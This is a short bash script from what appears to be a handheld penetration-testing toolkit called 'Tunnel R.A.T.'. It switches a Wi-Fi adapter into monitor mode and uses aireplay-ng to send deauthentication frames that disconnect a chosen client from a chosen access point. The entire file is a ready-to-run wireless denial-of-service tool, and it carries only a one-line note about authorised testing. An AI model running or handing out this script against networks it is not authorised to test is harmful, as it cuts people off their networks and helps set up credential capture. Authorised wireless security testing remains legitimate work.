#!/usr/bin/env bash
# deauth.sh <CLIENT_MAC> <AP_BSSID> <CHANNEL> <COUNT>  (Tunnel R.A.T. uConsole)
# Sends deauth frames via aireplay-ng. Needs an adapter that supports monitor
# mode (external USB adapter recommended; the onboard CM4 card usually can't).
# For authorised testing of networks you own only.
set -u
CLIENT="${1:?client MAC}"; BSSID="${2:?AP BSSID}"; CH="${3:-6}"; COUNT="${4:-10}"
source /opt/tunnel-rat/tr-lib.sh 2>/dev/null || true
IFACE="$(tr_find_adapter 2>/dev/null)"; IFACE="${IFACE:-wlan0}"
command -v aireplay-ng >/dev/null || { echo "aircrack-ng not installed"; exit 1; }
echo "Using $IFACE -> monitor mode on channel $CH"
sudo airmon-ng check kill >/dev/null 2>&1 || true
sudo airmon-ng start "$IFACE" "$CH" >/dev/null 2>&1 || true
MON="${IFACE}mon"; [ -e "/sys/class/net/$MON" ] || MON="$IFACE"
echo "Deauth: client=$CLIENT ap=$BSSID count=$COUNT via $MON"
sudo aireplay-ng --deauth "$COUNT" -a "$BSSID" -c "$CLIENT" "$MON"
echo "Done. Restoring managed mode…"
sudo airmon-ng stop "$MON" >/dev/null 2>&1 || true
sudo systemctl restart NetworkManager 2>/dev/null || true
